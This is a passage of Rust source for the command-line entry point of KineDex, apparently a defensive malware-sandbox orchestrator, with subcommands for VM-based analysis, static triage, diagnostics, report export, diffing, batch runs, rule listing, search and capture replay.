use anyhow::{Context, Result};
use clap::{Parser, Subcommand, ValueEnum};
use kinedex_analyzer::{
    AnalysisReport, ExtractedIocs, Severity, StaticTriageSummary, classify_mitre_tactic,
    merge_sarif_reports, render_all_soc_artifacts, render_attack_navigator_layer,
    render_defanged_iocs, render_iocs_json, render_iocs_jsonl, render_markdown_summary,
    render_misp_event, render_sarif_report, render_sigma_rule, render_stix_bundle,
    render_yara_rule,
    rules::{RuleDefinition, load_rules},
    triage_sample,
};
use kinedex_ecosystem::{VespDexCaptureV1, discover_ecosystem_tools, validate_vespdex_capture};
use kinedex_network::{NetworkMode, SinkholeConfig};
use kinedex_orchestrator::{AnalysisRequest, Orchestrator, OrchestratorEvent, replay_capture_file};
use kinedex_protocol::ExecutionPolicy;
use kinedex_vm::{
    SandboxPreset, VmBackendKind, VmConfig, probe_hypervisors, verify_vm_prerequisites,
};
use std::collections::BTreeSet;
use std::net::{Ipv4Addr, SocketAddr};
use std::path::{Path, PathBuf};
use tokio::sync::broadcast;

#[derive(Debug, Parser)]
#[command(
    name = "kinedex",
    version,
    about = "KineDex dynamic malware sandbox orchestrator (VespDex & AsphDex compatible)"
)]
struct Cli {
    /// Launch the KineDex desktop GUI executable
    #[arg(long)]
    gui: bool,
    #[command(subcommand)]
    command: Option<Commands>,
}

#[derive(Debug, Clone, Copy, ValueEnum)]
enum BackendArg {
    DryRun,
    Hyperv,
    Qemu,
    Vbox,
}

impl From<BackendArg> for VmBackendKind {
    fn from(val: BackendArg) -> Self {
        match val {
            BackendArg::DryRun => VmBackendKind::DryRun,
            BackendArg::Hyperv => VmBackendKind::HyperV,
            BackendArg::Qemu => VmBackendKind::Qemu,
            BackendArg::Vbox => VmBackendKind::VirtualBox,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, ValueEnum)]
enum ProfileArg {
    Quick,
    Standard,
    Deep,
    Offline,
}

impl From<ProfileArg> for SandboxPreset {
    fn from(val: ProfileArg) -> Self {
        match val {
            ProfileArg::Quick => Self::QuickTriage,
            ProfileArg::Standard => Self::Standard,
            ProfileArg::Deep => Self::DeepAnalysis,
            ProfileArg::Offline => Self::OfflineStatic,
        }
    }
}

fn resolve_execution_settings(
    profile: Option<ProfileArg>,
    timeout: Option<u64>,
    no_network: bool,
) -> (u64, NetworkMode, bool, bool) {
    let preset = profile.map(SandboxPreset::from);
    let resolved_timeout =
        timeout.unwrap_or_else(|| preset.map_or(30, SandboxPreset::timeout_secs));
    let network_mode = if no_network || preset == Some(SandboxPreset::OfflineStatic) {
        NetworkMode::Disabled
    } else {
        NetworkMode::HostOnlySinkhole
    };
    let capture_screenshots = preset.is_none_or(SandboxPreset::capture_screenshots);
    let collect_artifacts = preset.is_none_or(SandboxPreset::collect_artifacts);
    (
        resolved_timeout,
        network_mode,
        capture_screenshots,
        collect_artifacts,
    )
}

#[derive(Debug, Subcommand)]
enum Commands {
    /// Analyze a sample inside an isolated VM (defaults to safe dry-run simulator)
    Analyze {
        /// Path to target sample (bytes are only hashed & transferred, never run on host)
        sample: PathBuf,
        #[arg(long, value_enum, default_value_t = BackendArg::DryRun)]
        backend: BackendArg,
        #[arg(long, value_enum)]
        profile: Option<ProfileArg>,
        #[arg(long, default_value = "kinedex-win11-sandbox")]
        vm: String,
        #[arg(long, default_value = "clean-base")]
        snapshot: String,
        #[arg(long)]
        qemu_disk: Option<String>,
        #[arg(long)]
        qemu_qmp: Option<String>,
        #[arg(long)]
        qemu_overlay: bool,
        #[arg(long)]
        timeout: Option<u64>,
        #[arg(long, value_name = "SECS")]
        smart_idle: Option<u64>,
        #[arg(long, default_value = "./runs")]
        out: PathBuf,
        #[arg(long)]
        case_id: Option<String>,
        #[arg(long, default_value = "127.0.0.1:0")]
        listen: SocketAddr,
        #[arg(long)]
        dns_listen: Option<SocketAddr>,
        #[arg(long)]
        http_listen: Option<SocketAddr>,
        #[arg(long)]
        tls_listen: Option<SocketAddr>,
        #[arg(long)]
        dot_listen: Option<SocketAddr>,
        #[arg(long)]
        sinkhole_ip: Option<Ipv4Addr>,
        #[arg(long)]
        no_network: bool,
        /// Automatically invoke VespDex (if installed) to generate behavior.json
        #[arg(long)]
        vespdex: bool,
        /// Run full Dex Suite correlation (VespDex + Banshee + AsphDex static)
        #[arg(long)]
        suite: bool,
        /// Command-line arguments forwarded to the sample inside the guest VM (repeatable)
        #[arg(long = "arg")]
        args: Vec<String>,
    },
    /// Host-safe instant static PE, mitigations, capability & signature triage (file or directory, zero VM execution)
    Triage {
        /// Sample file or directory to inspect statically
        target: PathBuf,
        #[arg(long)]
        json: bool,
        /// Minimum static risk score filter (0..=100)
        #[arg(long, default_value_t = 0)]
        min_risk: u8,
        /// Optional output file path for OASIS SARIF v2.1.0 static findings
        #[arg(long)]
        sarif: Option<PathBuf>,
    },
    /// Probe hypervisors, sibling Dex ecosystem tools, and optional live VM prerequisites
    Doctor {
        #[arg(long, value_enum)]
        backend: Option<BackendArg>,
        #[arg(long, default_value = "kinedex-win11-sandbox")]
        vm: String,
        #[arg(long, default_value = "clean-base")]
        snapshot: String,
        #[arg(long)]
        qemu_disk: Option<String>,
        #[arg(long)]
        qemu_qmp: Option<String>,
        #[arg(long)]
        qemu_overlay: bool,
        /// Emit machine-readable JSON health & ecosystem report
        #[arg(long)]
        json: bool,
    },
    /// Validate a VespDex v1 capture.json file
    Validate { capture_file: PathBuf },
    /// Export an analysis run as STIX 2.1 bundle, defanged IOCs, Markdown, YARA, or Sigma rule
    Export {
        /// Run output directory (containing kinedex-report.json) or direct JSON report path
        run_dir: PathBuf,
        #[arg(long, value_enum, default_value_t = ExportFormat::Stix)]
        format: ExportFormat,
        #[arg(long)]
        out: Option<PathBuf>,
    },
    /// Compare two completed analysis runs (risk delta, ImpHash, added/removed MITRE rules & IOCs)
    Diff { run_a: PathBuf, run_b: PathBuf },
    /// Run sequential sandbox triage across multiple sample files or directories
    Batch {
        inputs: Vec<PathBuf>,
        #[arg(long, value_enum, default_value_t = BackendArg::DryRun)]
        backend: BackendArg,
        #[arg(long, value_enum)]
        profile: Option<ProfileArg>,
        #[arg(long, default_value = "kinedex-win11-sandbox")]
        vm: String,
        #[arg(long, default_value = "clean-base")]
        snapshot: String,
        #[arg(long)]
        qemu_disk: Option<String>,
        #[arg(long)]
        qemu_qmp: Option<String>,
        #[arg(long)]
        qemu_overlay: bool,
        #[arg(long)]
        timeout: Option<u64>,
        #[arg(long, value_name = "SECS")]
        smart_idle: Option<u64>,
        #[arg(long, default_value = "./runs")]
        out: PathBuf,
        #[arg(long, default_value = "127.0.0.1:0")]
        listen: SocketAddr,
        #[arg(long)]
        dns_listen: Option<SocketAddr>,
        #[arg(long)]
        http_listen: Option<SocketAddr>,
        #[arg(long)]
        tls_listen: Option<SocketAddr>,
        #[arg(long)]
        dot_listen: Option<SocketAddr>,
        #[arg(long)]
        sinkhole_ip: Option<Ipv4Addr>,
        #[arg(long)]
        no_network: bool,
        #[arg(long)]
        suite: bool,
        /// Optional merged OASIS SARIF v2.1.0 output for all batch findings
        #[arg(long)]
        sarif: Option<PathBuf>,
    },
    /// List and optionally validate embedded + custom MITRE ATT&CK rules
    Rules {
        #[arg(long, default_value = "./rules")]
        dir: PathBuf,
        #[arg(long)]
        validate: bool,
        /// Filter displayed rules by MITRE tactic (e.g. persistence, evasion, execution)
        #[arg(long)]
        tactic: Option<String>,
    },
    /// Search archived KineDex runs by query, MITRE ID, behavioral tag, ImpHash, or minimum risk
    Search {
        #[arg(default_value = "./runs")]
        runs_dir: PathBuf,
        #[arg(long)]
        query: Option<String>,
        #[arg(long)]
        mitre: Option<String>,
        #[arg(long)]
        tag: Option<String>,
        #[arg(long)]
        imphash: Option<String>,
        #[arg(long, default_value_t = 0)]
        min_risk: u8,
        #[arg(long)]
        json: bool,
    },
    /// Replay and re-analyze an existing standalone capture.json file without a VM
    Replay {
        /// Path to an existing capture.json file
        capture_file: PathBuf,
        /// Optional output directory for updated reports (defaults to capture parent dir)
        #[arg(long, short, alias = "out")]
        output: Option<PathBuf>,
        /// Optional case identifier override
        #[arg(long)]
        case_id: Option<String>,
        /// Print full analysis report as JSON
        #[arg(long)]
        json: bool,
    },
}

#[derive(Debug, Clone, Copy, ValueEnum)]
enum ExportFormat {
    Stix,
    Defanged,
    Markdown,
    Yara,
    Sigma,
    Navigator,
    Misp,
    Iocs,
    IocsJsonl,
    Sarif,
    All,
}

fn export_all_soc_artifacts(report: &AnalysisReport, dest_dir: &Path) -> Result<Vec<PathBuf>> {
    std::fs::create_dir_all(dest_dir)
        .with_context(|| format!("failed to create export directory {}", dest_dir.display()))?;
    let artifacts = render_all_soc_artifacts(report);
    let mut written = Vec::with_capacity(artifacts.len());
    for (name, body) in artifacts {
        let path = dest_dir.join(name);
        std::fs::write(&path, body)
            .with_context(|| format!("failed to write {}", path.display()))?;
        written.push(path);
    }
    Ok(written)
}

#[tokio::main]
async fn main() -> Result<()> {
    tracing_subscriber::fmt().with_env_filter("info").init();

    let cli = Cli::parse();
    if cli.gui || cli.command.is_none() {
        let gui_exe = if cfg!(windows) {
            "kinedex-gui.exe"
        } else {
            "kinedex-gui"
        };
        let sibling = std::env::current_exe()
            .ok()
            .and_then(|p| p.parent().map(|d| d.join(gui_exe)))
            .filter(|p| p.is_file())
            .unwrap_or_else(|| PathBuf::from(gui_exe));
        let spawned = std::process::Command::new(&sibling).spawn();
        match spawned {
            Ok(_) => return Ok(()),
            Err(err) if cli.gui => {
                anyhow::bail!("failed to launch {}: {err}", sibling.display());
            }
            Err(_) => {
                println!("Kullanım için `kinedex --help` çalıştırın veya `kinedex-gui` başlatın.");
                return Ok(());
            }
        }
    }

    match cli.command.expect("checked above") {
        Commands::Analyze {
            sample,
            backend,
            profile,
            vm,
            snapshot,
            qemu_disk,
            qemu_qmp,
            qemu_overlay,
            timeout,
            smart_idle,
            out,
            case_id,
            listen,
            dns_listen,
            http_listen,
            tls_listen,
            dot_listen,
            sinkhole_ip,
            no_network,
            vespdex,
            suite,
            args,
        } => {
            let (resolved_timeout, network_mode, capture_screenshots, collect_artifacts) =
                resolve_execution_settings(profile, timeout, no_network);
            let sinkhole_config = build_sinkhole_override(
                listen,
                network_mode,
                dns_listen,
                http_listen,
                tls_listen,
                dot_listen,
                sinkhole_ip,
            );
            let req = AnalysisRequest {
                sample_path: sample,
                case_id,
                backend: backend.into(),
                vm_config: VmConfig {
                    vm_name: vm,
                    snapshot_name: snapshot,
                    qemu_disk_image: qemu_disk.filter(|s| !s.trim().is_empty()),
                    qemu_qmp_addr: qemu_qmp.filter(|s| !s.trim().is_empty()),
                    qemu_ephemeral_overlay: qemu_overlay,
                    ..Default::default()
                },
                network_mode,
                agent_listen_addr: listen,
                agent_connect_timeout_secs: 30,
                execution_policy: ExecutionPolicy {
                    timeout_secs: resolved_timeout,
                    args,
                    capture_screenshots,
                    collect_artifacts,
                },
                output_dir: out,
                sinkhole_config,
                smart_idle_secs: smart_idle.filter(|&s| s > 0),
                run_vespdex: vespdex || suite,
                run_banshee: suite,
                run_asphdex_static: suite,
            };

            let (tx, mut rx) = broadcast::channel(128);
            let printer = tokio::spawn(async move {
                while let Ok(ev) = rx.recv().await {
                    match ev {
                        OrchestratorEvent::StageChanged(stage) => {
                            println!("[STAGE] {}", stage.label());
                        }
                        OrchestratorEvent::SampleHashed {
                            case_id,
                            sha256,
                            size_bytes,
                            static_pe,
                        } => {
                            println!(
                                "[SAMPLE] case={case_id} sha256={sha256} size={size_bytes}B pe={} arch={} entropy={:.2}",
                                static_pe.is_pe, static_pe.arch, static_pe.file_entropy
                            );
                        }
                        OrchestratorEvent::AgentConnected { hostname, os_arch } => {
                            println!("[AGENT] connected host={hostname} arch={os_arch}");
                        }
                        OrchestratorEvent::TelemetryReceived(ev) => {
                            println!(
                                "[EVENT] {} | {} | {}",
                                ev.timestamp,
                                ev.kind.as_str(),
                                ev.detail
                            );
                        }
                        OrchestratorEvent::Completed(outcome) => {
                            println!(
                                "[DONE] {} events | risk={}/100 ({}) | html={}",
                                outcome.event_count,
                                outcome.report.risk_score,
                                outcome.report.verdict,
                                outcome.html_report_path.display()
                            );
                        }
                        OrchestratorEvent::Cancelled => {
                            println!("[CANCELLED] Analiz kullanıcı tarafından iptal edildi");
                        }
                        OrchestratorEvent::Failed(err) => {
                            eprintln!("[ERROR] {err}");
                        }
                    }
                }
            });

            let outcome = Orchestrator::run(req, Some(tx)).await?;
            let _ = printer.await;
            if let Some(dp) = &outcome.report.dynamic_profile {
                println!(
                    "[PROFILE] span={}s max_gap={}s children={} depth={} etw={} agent={} net={} sim={}",
                    dp.observed_span_secs,
                    dp.max_idle_gap_secs,
                    dp.child_process_count,
                    dp.max_process_tree_depth,
                    dp.etw_events,
                    dp.agent_events,
                    dp.net_sink_events,
                    dp.sim_events
                );
            }
            if !outcome.report.findings.is_empty() {
                println!("\n=== Tespit Edilen Davranışsal Bulgular ===");
                for f in &outcome.report.findings {
                    println!(
                        "- [{}] {} ({}) -> {}",
                        f.severity.label(),
                        f.title,
                        f.rule_id,
                        f.mitre_technique
                    );
                }
            }
            if let Some(beh) = &outcome.vespdex_behavior_path {
                if let Some(vsum) = &outcome.vespdex_summary {
                    println!(
                        "\nVespDex AsphDex Raporu : {} ({} olay, {} süreç, {} ilişkisiz)",
                        beh.display(),
                        vsum.event_count,
                        vsum.process_count,
                        vsum.unattributed_events
                    );
                } else {
                    println!("\nVespDex AsphDex Raporu : {}", beh.display());
                }
            } else {
                println!(
                    "\nVespDex ile analiz etmek için:\n  vespdex \"{}\" --output behavior.json",
                    outcome.capture_path.display()
                );
            }
            if let Some(bsum) = &outcome.banshee_summary {
                println!(
                    "Banshee Ağ IOC'leri    : {} gözlem ({})",
                    bsum.iocs.len(),
                    outcome
                        .banshee_iocs_path
                        .as_ref()
                        .map_or_else(String::new, |p| p.display().to_string())
                );
            }
            if let Some(asum) = &outcome.asphdex_summary {
                let skor_str = asum
                    .score
                    .map_or_else(|| "n/a".to_string(), |s| format!("{s}/100"));
                let verdict_str = asum.verdict.as_deref().unwrap_or("n/a");
                println!(
                    "AsphDex Statik Özeti   : skor={skor_str} verdict={verdict_str} yara={} coverage={} behavior={} mitre={} ({})",
                    asum.yara_hits.len(),
                    asum.yara_coverage.as_deref().unwrap_or("-"),
                    asum.behavior_attached,
                    asum.mitre_techniques.len(),
                    outcome
                        .asphdex_static_path
                        .as_ref()
                        .map_or_else(String::new, |p| p.display().to_string())
                );
            }
        }
        Commands::Triage {
            target,
            json,
            min_risk,
            sarif,
        } => {
            let is_dir = target.is_dir();
            let summaries = run_triage_target(&target)?;
            let filtered: Vec<&StaticTriageSummary> = summaries
                .iter()
                .filter(|s| s.risk_score >= min_risk)
                .collect();
            if let Some(sarif_path) = sarif {
                if let Some(parent) = sarif_path.parent()
                    && !parent.as_os_str().is_empty()
                {
                    std::fs::create_dir_all(parent).with_context(|| {
                        format!("failed to create directory {}", parent.display())
                    })?;
                }
                std::fs::write(&sarif_path, render_triage_sarif(&filtered))
                    .with_context(|| format!("failed to write {}", sarif_path.display()))?;
                if !json {
                    println!("SARIF EXPORTED: {}", sarif_path.display());
                }
            }
            if !is_dir {
                if json {
                    if let Some(single) = filtered.first() {
                        println!(
                            "{}",
                            serde_json::to_string_pretty(single)
                                .context("failed to serialize static triage JSON")?
                        );
                    } else {
                        println!("null");
                    }
                } else if let Some(single) = filtered.first() {
                    print_triage_summary(single);
                } else {
                    println!(
                        "(min_risk={min_risk} filtresi altında kaldı: {} ({}/100))",
                        summaries[0].sample_name, summaries[0].risk_score
                    );
                }
            } else if json {
                let doc = serde_json::json!({
                    "totalScanned": summaries.len(),
                    "matched": filtered.len(),
                    "minRisk": min_risk,
                    "results": filtered,
                });
                println!(
                    "{}",
                    serde_json::to_string_pretty(&doc)
                        .context("failed to serialize directory static triage JSON")?
                );
            } else {
                print_triage_table(summaries.len(), min_risk, &filtered);
            }
        }
        Commands::Doctor {
            backend,
            vm,
            snapshot,
            qemu_disk,
            qemu_qmp,
            qemu_overlay,
            json,
        } => {
            let report =
                build_doctor_report(backend, vm, snapshot, qemu_disk, qemu_qmp, qemu_overlay).await;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&doctor_report_json(&report))
                        .context("failed to serialize doctor JSON report")?
                );
            } else {
                print_doctor_report(&report);
            }
        }
        Commands::Validate { capture_file } => {
            let raw = std::fs::read_to_string(&capture_file)
                .with_context(|| format!("failed to read {}", capture_file.display()))?;
            let doc: VespDexCaptureV1 = serde_json::from_str(&raw)
                .with_context(|| "invalid VespDex capture JSON structure")?;
            validate_vespdex_capture(&doc)?;
            println!(
                "VALID: caseId={} events={} sha256={}",
                doc.case_id,
                doc.events.len(),
                doc.sample_sha256
            );
        }
        Commands::Export {
            run_dir,
            format,
            out,
        } => {
            let (report, target_dir) = load_report_and_dir(&run_dir)?;
            if matches!(format, ExportFormat::All) {
                let dest_dir = out.unwrap_or(target_dir);
                let written = export_all_soc_artifacts(&report, &dest_dir)?;
                println!(
                    "EXPORTED ALL ({} files): {}",
                    written.len(),
                    dest_dir.display()
                );
            } else {
                let (default_name, rendered) = match format {
                    ExportFormat::Stix => ("stix-bundle.json", render_stix_bundle(&report)),
                    ExportFormat::Defanged => ("iocs-defanged.txt", render_defanged_iocs(&report)),
                    ExportFormat::Markdown => ("summary.md", render_markdown_summary(&report)),
                    ExportFormat::Yara => ("rule.yar", render_yara_rule(&report)),
                    ExportFormat::Sigma => ("sigma-rule.yml", render_sigma_rule(&report)),
                    ExportFormat::Navigator => {
                        ("attack-layer.json", render_attack_navigator_layer(&report))
                    }
                    ExportFormat::Misp => ("misp-event.json", render_misp_event(&report)),
                    ExportFormat::Iocs => ("iocs.json", render_iocs_json(&report)),
                    ExportFormat::IocsJsonl => ("iocs.jsonl", render_iocs_jsonl(&report)),
                    ExportFormat::Sarif => ("sarif-report.json", render_sarif_report(&report)),
                    ExportFormat::All => unreachable!(),
                };
                let out_path = out.unwrap_or_else(|| target_dir.join(default_name));
                std::fs::write(&out_path, rendered)
                    .with_context(|| format!("failed to write {}", out_path.display()))?;
                println!("EXPORTED: {}", out_path.display());
            }
        }
        Commands::Diff { run_a, run_b } => {
            let (rep_a, _) = load_report_and_dir(&run_a)?;
            let (rep_b, _) = load_report_and_dir(&run_b)?;
            print_run_diff(&rep_a, &rep_b);
        }
        Commands::Batch {
            inputs,
            backend,
            profile,
            vm,
            snapshot,
            qemu_disk,
            qemu_qmp,
            qemu_overlay,
            timeout,
            smart_idle,
            out,
            listen,
            dns_listen,
            http_listen,
            tls_listen,
            dot_listen,
            sinkhole_ip,
            no_network,
            suite,
            sarif,
        } => {
            let targets = collect_batch_targets(&inputs)?;
            if targets.is_empty() {
                anyhow::bail!("no input sample files found in provided paths");
            }
            std::fs::create_dir_all(&out)
                .with_context(|| format!("failed to create {}", out.display()))?;

            let mut summary_rows = Vec::with_capacity(targets.len());
            let mut batch_reports = Vec::with_capacity(targets.len());
            let (resolved_timeout, network_mode, capture_screenshots, collect_artifacts) =
                resolve_execution_settings(profile, timeout, no_network);
            let batch_sinkhole = build_sinkhole_override(
                listen,
                network_mode,
                dns_listen,
                http_listen,
                tls_listen,
                dot_listen,
                sinkhole_ip,
            );
            println!(
                "=== KineDex Batch Triage ({} samples, backend={:?}, timeout={}s) ===",
                targets.len(),
                backend,
                resolved_timeout
            );
            println!(
                "{:<32} | {:>7} | {:>8} | {:<18} | Case ID",
                "Sample", "Risk", "Findings", "ImpHash"
            );
            println!("{}", "-".repeat(92));

            let backend_kind: VmBackendKind = backend.into();
            let vm_disk = qemu_disk.filter(|s| !s.trim().is_empty());
            let vm_qmp = qemu_qmp.filter(|s| !s.trim().is_empty());

            for sample_path in targets {
                let name = sample_path
                    .file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or("sample")
                    .to_string();
                let req = AnalysisRequest {
                    sample_path: sample_path.clone(),
                    case_id: None,
                    backend: backend_kind,
                    vm_config: VmConfig {
                        vm_name: vm.clone(),
                        snapshot_name: snapshot.clone(),
                        qemu_disk_image: vm_disk.clone(),
                        qemu_qmp_addr: vm_qmp.clone(),
                        qemu_ephemeral_overlay: qemu_overlay,
                        ..Default::default()
                    },
                    network_mode,
                    agent_listen_addr: listen,
                    agent_connect_timeout_secs: 30,
                    execution_policy: ExecutionPolicy {
                        timeout_secs: resolved_timeout,
                        args: Vec::new(),
                        capture_screenshots,
                        collect_artifacts,
                    },
                    output_dir: out.clone(),
                    sinkhole_config: batch_sinkhole.clone(),
                    smart_idle_secs: smart_idle.filter(|&s| s > 0),
                    run_vespdex: suite,
                    run_banshee: suite,
                    run_asphdex_static: suite,
                };
                let outcome = Orchestrator::run(req, None).await?;
                let imphash_short = outcome
                    .report
                    .static_pe
                    .as_ref()
                    .and_then(|p| p.import_hash.as_deref())
                    .map(|h| h[..h.len().min(16)].to_string())
                    .unwrap_or_else(|| "-".to_string());
                println!(
                    "{:<32} | {:>3}/100 | {:>8} | {:<18} | {}",
                    truncate_col(&name, 32),
                    outcome.report.risk_score,
                    outcome.report.findings.len(),
                    imphash_short,
                    outcome.case_id
                );
                summary_rows.push(serde_json::json!({
                    "sample": name,
                    "path": sample_path,
                    "caseId": outcome.case_id,
                    "sha256": outcome.sample_sha256,
                    "riskScore": outcome.report.risk_score,
                    "verdict": outcome.report.verdict,
                    "findingCount": outcome.report.findings.len(),
                    "tags": outcome.report.tags,
                    "killChainStages": outcome.report.kill_chain.len(),
                    "eventCount": outcome.event_count,
                    "importHash": outcome.report.static_pe.as_ref().and_then(|p| p.import_hash.as_deref()),
                    "htmlReport": outcome.html_report_path,
                    "reportJson": outcome.report_json_path,
                }));
                batch_reports.push(outcome.report);
            }

            let batch_path = out.join("batch-summary.json");
            let doc = serde_json::json!({
                "totalSamples": summary_rows.len(),
                "results": summary_rows,
            });
            std::fs::write(&batch_path, serde_json::to_string_pretty(&doc)? + "\n")
                .with_context(|| format!("failed to write {}", batch_path.display()))?;
            println!("\nBATCH SUMMARY: {}", batch_path.display());

            if let Some(sarif_path) = sarif {
                if let Some(parent) = sarif_path.parent()
                    && !parent.as_os_str().is_empty()
                {
                    std::fs::create_dir_all(parent)?;
                }
                let report_refs: Vec<&AnalysisReport> = batch_reports.iter().collect();
                let merged = merge_sarif_reports(&report_refs, "dynamic-batch");
                std::fs::write(&sarif_path, merged)
                    .with_context(|| format!("failed to write {}", sarif_path.display()))?;
                println!("BATCH SARIF  : {}", sarif_path.display());
            }
        }
        Commands::Rules {
            dir,
            validate,
            tactic,
        } => {
            if validate {
                validate_rules_dir(&dir)?;
            }
            let loaded = load_rules(dir.is_dir().then_some(dir.as_path()));
            let shown = filter_rules_by_tactic(&loaded, tactic.as_deref());
            let mut critical = 0usize;
            let mut high = 0usize;
            let mut medium = 0usize;
            let mut low = 0usize;
            for r in &shown {
                match r.severity {
                    Severity::Critical => critical += 1,
                    Severity::High => high += 1,
                    Severity::Medium => medium += 1,
                    Severity::Low | Severity::Info => low += 1,
                }
            }
            println!(
                "=== KineDex MITRE Kuralları ({} adet | CRITICAL={} HIGH={} MEDIUM={} LOW={}) ===",
                shown.len(),
                critical,
                high,
                medium,
                low
            );
            for r in shown {
                println!(
                    "- [{}] {:<12} | {:<45} | {}",
                    r.severity.label(),
                    r.id,
                    r.mitre_technique,
                    r.title
                );
            }
        }
        Commands::Search {
            runs_dir,
            query,
            mitre,
            tag,
            imphash,
            min_risk,
            json,
        } => {
            let filters = SearchFilters {
                query,
                mitre,
                tag,
                imphash,
                min_risk,
            };
            let matches = search_reports_in_dir(&runs_dir, &filters)?;
            if json {
                let rows: Vec<serde_json::Value> = matches
                    .iter()
                    .map(|rep| {
                        serde_json::json!({
                            "caseId": rep.case_id,
                            "sha256": rep.sample_sha256,
                            "riskScore": rep.risk_score,
                            "verdict": rep.verdict,
                            "tags": rep.tags,
                            "importHash": rep.static_pe.as_ref().and_then(|p| p.import_hash.as_deref()),
                            "findingCount": rep.findings.len(),
                        })
                    })
                    .collect();
                println!("{}", serde_json::to_string_pretty(&rows)?);
            } else {
                print_search_results(&matches);
            }
        }
        Commands::Replay {
            capture_file,
            output,
            case_id,
            json,
        } => {
            let report = replay_capture_file(&capture_file, output.as_deref(), case_id.as_deref())?;
            if json {
                println!("{}", serde_json::to_string_pretty(&report)?);
            } else {
                println!(
                    "[REPLAY] case={} events={} risk={}/100 ({}) findings={}",
                    report.case_id,
                    report.total_events,
                    report.risk_score,
                    report.verdict,
                    report.findings.len()
                );
                if let Some(dest) = &output {
                    println!("[REPLAY] report={}", dest.join("report.html").display());
                }
                for f in &report.findings {
                    println!(
                        "  - [{:?}] {} ({}) — {}",
                        f.severity, f.rule_id, f.mitre_technique, f.title
                    );
                }
            }
        }
    }

    Ok(())
}

fn load_report_and_dir(path: &Path) -> Result<(AnalysisReport, PathBuf)> {
    let report_path = if path.is_dir() {
        path.join("kinedex-report.json")
    } else {
        path.to_path_buf()
    };
    let raw = std::fs::read_to_string(&report_path)
        .with_context(|| format!("failed to read {}", report_path.display()))?;
    let report: AnalysisReport = serde_json::from_str(&raw)
        .with_context(|| format!("invalid AnalysisReport JSON in {}", report_path.display()))?;
    let dir = if path.is_dir() {
        path.to_path_buf()
    } else {
        report_path
            .parent()
            .unwrap_or_else(|| Path::new("."))
            .to_path_buf()
    };
    Ok((report, dir))
}

fn run_triage_target(target: &Path) -> Result<Vec<StaticTriageSummary>> {
    if target.is_dir() {
        let mut files = Vec::new();
        for entry in std::fs::read_dir(target)
            .with_context(|| format!("failed to read directory {}", target.display()))?
        {
            let child = entry?.path();
            if child.is_file() {
                files.push(child);
            }
        }
        files.sort();
        if files.is_empty() {
            anyhow::bail!("no sample files found in directory {}", target.display());
        }
        let mut summaries = Vec::with_capacity(files.len());
        for file in files {
            summaries.push(run_triage_file(&file)?);
        }
        Ok(summaries)
    } else if target.is_file() {
        Ok(vec![run_triage_file(target)?])
    } else {
        anyhow::bail!("triage target does not exist: {}", target.display());
    }
}

fn triage_summary_to_report(summary: &StaticTriageSummary) -> AnalysisReport {
    AnalysisReport {
        case_id: summary.sample_name.clone(),
        sample_sha256: summary.sample_sha256.clone(),
        sample_size_bytes: summary.sample_size_bytes,
        risk_score: summary.risk_score,
        verdict: summary.verdict.clone(),
        static_pe: Some(summary.pe.clone()),
        findings: summary.findings.clone(),
        iocs: ExtractedIocs::default(),
        total_events: 0,
        suite_correlation: None,
        screenshots: Vec::new(),
        decoded_commands: summary.decoded_commands.clone(),
        quarantined_artifacts: Vec::new(),
        tags: summary.tags.clone(),
        kill_chain: summary.kill_chain.clone(),
        score_breakdown: summary.score_breakdown.clone(),
        console_preview: Vec::new(),
        capabilities: summary.capabilities.clone(),
        static_lnk: summary.lnk.clone(),
        non_pe_binary: summary.non_pe_binary.clone(),
        dynamic_profile: None,
    }
}

fn build_sinkhole_override(
    listen_addr: SocketAddr,
    network_mode: NetworkMode,
    dns_listen: Option<SocketAddr>,
    http_listen: Option<SocketAddr>,
    tls_listen: Option<SocketAddr>,
    dot_listen: Option<SocketAddr>,
    sinkhole_ip: Option<Ipv4Addr>,
) -> Option<SinkholeConfig> {
    if dns_listen.is_none()
        && http_listen.is_none()
        && tls_listen.is_none()
        && dot_listen.is_none()
        && sinkhole_ip.is_none()
    {
        return None;
    }
    let listen_v4 = match listen_addr.ip() {
        std::net::IpAddr::V4(v4) if !v4.is_unspecified() => Some(v4),
        _ => None,
    };
    let resolved_sink_ip = sinkhole_ip
        .or_else(|| listen_v4.filter(|ip| !ip.is_loopback()))
        .unwrap_or(Ipv4Addr::LOCALHOST);
    let default_ip = listen_v4.or(sinkhole_ip).unwrap_or(Ipv4Addr::LOCALHOST);
    Some(SinkholeConfig {
        mode: network_mode,
        dns_bind_addr: dns_listen.unwrap_or_else(|| {
            if !default_ip.is_loopback() {
                SocketAddr::from((default_ip, 53))
            } else {
                SocketAddr::from((default_ip, 0))
            }
        }),
        http_bind_addr: http_listen.unwrap_or_else(|| {
            if !default_ip.is_loopback() {
                SocketAddr::from((default_ip, 80))
            } else {
                SocketAddr::from((default_ip, 0))
            }
        }),
        tls_bind_addr: tls_listen
            .or_else(|| (!default_ip.is_loopback()).then(|| SocketAddr::from((default_ip, 443)))),
        dot_bind_addr: dot_listen
            .or_else(|| (!default_ip.is_loopback()).then(|| SocketAddr::from((default_ip, 853)))),
        udp_quic_bind_addr: (!default_ip.is_loopback())
            .then(|| SocketAddr::from((default_ip, 443))),
        sinkhole_ip: resolved_sink_ip,
        pcap_path: None,
    })
}

fn filter_rules_by_tactic<'a>(
    rules: &'a [RuleDefinition],
    tactic: Option<&str>,
) -> Vec<&'a RuleDefinition> {
    let Some(needle) = tactic.map(str::trim).filter(|s| !s.is_empty()) else {
        return rules.iter().collect();
    };
    let lower = needle.to_ascii_lowercase();
    rules
        .iter()
        .filter(|r| {
            classify_mitre_tactic(&r.mitre_technique)
                .to_ascii_lowercase()
                .contains(&lower)
                || r.mitre_technique.to_ascii_lowercase().contains(&lower)
        })
        .collect()
}

fn render_triage_sarif(summaries: &[&StaticTriageSummary]) -> String {
    let reports: Vec<AnalysisReport> = summaries
        .iter()
        .map(|s| triage_summary_to_report(s))
        .collect();
    let refs: Vec<&AnalysisReport> = reports.iter().collect();
    merge_sarif_reports(&refs, "static-triage")
}

fn print_triage_table(total_scanned: usize, min_risk: u8, matches: &[&StaticTriageSummary]) {
    println!(
        "=== KineDex Dizin Statik Triyajı ({} / {} dosya | min_risk={}) ===",
        matches.len(),
        total_scanned,
        min_risk
    );
    if matches.is_empty() {
        println!("(eşleşen örnek yok)");
        return;
    }
    println!(
        "{:<30} | {:>7} | {:<9} | {:>5} | {:<18} | Capabilities",
